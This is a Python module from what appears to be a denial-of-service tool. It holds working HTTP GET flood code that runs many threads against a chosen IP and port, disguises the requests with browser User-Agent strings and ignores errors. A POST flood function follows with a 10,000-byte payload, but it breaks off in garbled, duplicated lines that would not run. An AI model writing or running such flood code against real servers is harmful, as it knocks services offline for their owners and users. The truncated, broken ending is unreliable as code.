# modules/http_flood.py
import threading
import time
import requests
import random
from utils.colors import *

def http_get_flood(target_ip, target_port, threads, duration):
    print(f"{GREEN}Starting HTTP GET Flood on {target_ip}:{target_port}{RESET}")
    print(f"{YELLOW}Threads: {threads} | Duration: {duration}s{RESET}")
    
    def worker():
        end_time = time.time() + duration
        while time.time() < end_time:
            try:
                headers = {
                    'User-Agent': random.choice([
                        'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
                        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)',
                        'Mozilla/5.0 (X11; Linux x86_64)'
                    ])
                }
                requests.get(f"http://{target_ip}:{target_port}", 
                           headers=headers, timeout=5)
            except:
                pass
    
    thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=worker)
        t.start()
        thread_list.append(t)
    
    for t in thread_list:
        t.join()
    
    print(f"{GREEN}Attack completed!{RESET}")

def http_post_flood(target_ip, target_port, threads, duration):
    print(f"{GREEN}Starting HTTP POST Flood on {target_ip}:{target_port}{RESET}")
    
    def worker():
        end_time = time.time() + duration
        data = {'data': 'A' * 10000}  # Large payload
        while time.time() < end_time
        while time.time() < end_time